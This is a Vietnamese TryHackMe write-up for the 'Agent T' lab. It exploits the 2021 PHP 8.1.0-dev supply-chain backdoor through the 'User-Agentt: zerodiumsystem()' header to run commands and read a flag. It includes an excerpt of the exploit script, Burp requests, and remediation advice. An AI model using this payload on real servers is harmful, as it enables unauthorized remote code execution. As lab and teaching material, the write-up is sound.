# 🕵️ Agent T — TryHackMe Write-up

> **Chủ đề:** PHP 8.1.0-dev Backdoor · Remote Code Execution (RCE)
> **Độ khó:** Easy
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 17/12/2026

---

## 📌 Tóm tắt (TL;DR)

Server chạy phiên bản **PHP 8.1.0-dev** — bản dev này từng bị cài **backdoor** (sự cố chuỗi cung ứng tháng 3/2021). Backdoor cho phép **RCE** bằng cách thêm header:

```http
User-Agentt: zerodiumsystem('<command>');
```

Khai thác để chạy lệnh tùy ý → `find / -name "*flag*"` → flag ở **`/flag.txt`** → `cat /flag.txt`.

---

## 🗺️ Mục lục

1. [Reconnaissance](#1--reconnaissance)
2. [Nhận diện lỗ hổng — PHP 8.1.0-dev backdoor](#2--nhận-diện-lỗ-hổng--php-810-dev-backdoor)
3. [Khai thác RCE](#3--khai-thác-rce)
4. [Tìm & Lấy Flag](#4--tìm--lấy-flag)
5. [Bài học & Cách phòng chống](#5--bài-học--cách-phòng-chống)

---

## 1. 🔍 Reconnaissance

Giao diện trông như có nhiều thứ để khai thác nhưng soi một hồi **không thấy endpoint hữu ích**; `dirsearch` cũng **không ra thư mục** gì đáng chú ý.

Điểm mấu chốt nằm ở `nmap` **-sV** (quét version):

```bash
nmap -sV <SERVER_IP>
```

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    PHP cli server 5.5 or later (PHP 8.1.0-dev)
|_http-title: Admin Dashboard
```

→ Server đang chạy **PHP 8.1.0-dev**. Đây là manh mối quyết định.

---

## 2. 🎯 Nhận diện lỗ hổng — PHP 8.1.0-dev backdoor

Tra cứu `PHP 8.1.0-dev` cho thấy: bản dev này được phát hành kèm **backdoor** vào **28/03/2021** (mã nguồn PHP bị can thiệp). Khi phiên bản dính backdoor chạy trên server, attacker có thể **thực thi code tùy ý** chỉ bằng cách gửi header **`User-Agentt`** (hai chữ `t`) với payload `zerodiumsystem('<cmd>')`.

Exploit công khai (Python) minh họa cơ chế này:

![PHP 8.1.0-dev exploit script](images/agentt-01-exploit-script.png)

```python
headers = {
  "User-Agent": "Mozilla/5.0 ...",
  "User-Agentt": "zerodiumsystem('" + cmd + "');"
}
response = request.get(host, headers=headers, allow_redirects=False)
```

Không cần script, ta có thể khai thác thủ công bằng **Burp Suite** (sửa header rồi gửi).

---

## 3. 💥 Khai thác RCE

Bắt request tới trang chủ bằng Burp, thêm header `User-Agentt` với lệnh cần chạy:

![Burp RCE](images/agentt-02-burp-rce.png)

```http
GET / HTTP/1.1
Host: <SERVER_IP>
User-Agent: Mozilla/5.0 ...
User-Agentt: zerodiumsystem('id');
```

Output của lệnh trả về **ngay trong response** (phần nội dung đứng **trước** `<!DOCTYPE html>`). → RCE thành công.

---

## 4. 🚩 Tìm & Lấy Flag

Dùng RCE để tìm file flag trên toàn hệ thống:

```http
User-Agentt: zerodiumsystem('find / -name "*flag*"');
```

Trong đống kết quả (nhiều `/sys/.../flags` nhiễu), có một dòng đáng chú ý:

```text
/flag.txt
```

Đọc nó:

```http
User-Agentt: zerodiumsystem('cat /flag.txt');
```

Response trả về flag:

```text
flag{****************}
```

> 🎉 Hoàn thành: phát hiện PHP 8.1.0-dev qua `nmap -sV`, khai thác backdoor `User-Agentt: zerodiumsystem()` để RCE, rồi đọc `/flag.txt`.

---

## 5. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- **Luôn quét version (`nmap -sV`)** — nhiều lỗ hổng "ăn liền" đến từ đúng một phiên bản dính CVE/backdoor, không nằm ở endpoint nào cả.
- PHP 8.1.0-dev backdoor: RCE qua header `User-Agentt: zerodiumsystem('<cmd>')` — nhớ đúng header **hai chữ `t`**.
- Output lệnh nằm **trước** `<!DOCTYPE html>` trong response (vì thế exploit hay `split('<!DOCTYPE html>')` để lấy phần stdout).

### Về phía phòng thủ (Remediation)
- **Không bao giờ chạy bản `-dev`/nightly** của phần mềm trên production; chỉ dùng release ổn định từ nguồn chính thống đã verify (checksum/chữ ký).
- Theo dõi cảnh báo **supply-chain**; cập nhật/vá ngay khi có thông báo mã nguồn bị can thiệp.
- Đặt WAF/filter chặn header bất thường; chạy service với quyền tối thiểu để giảm thiệt hại khi bị RCE.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
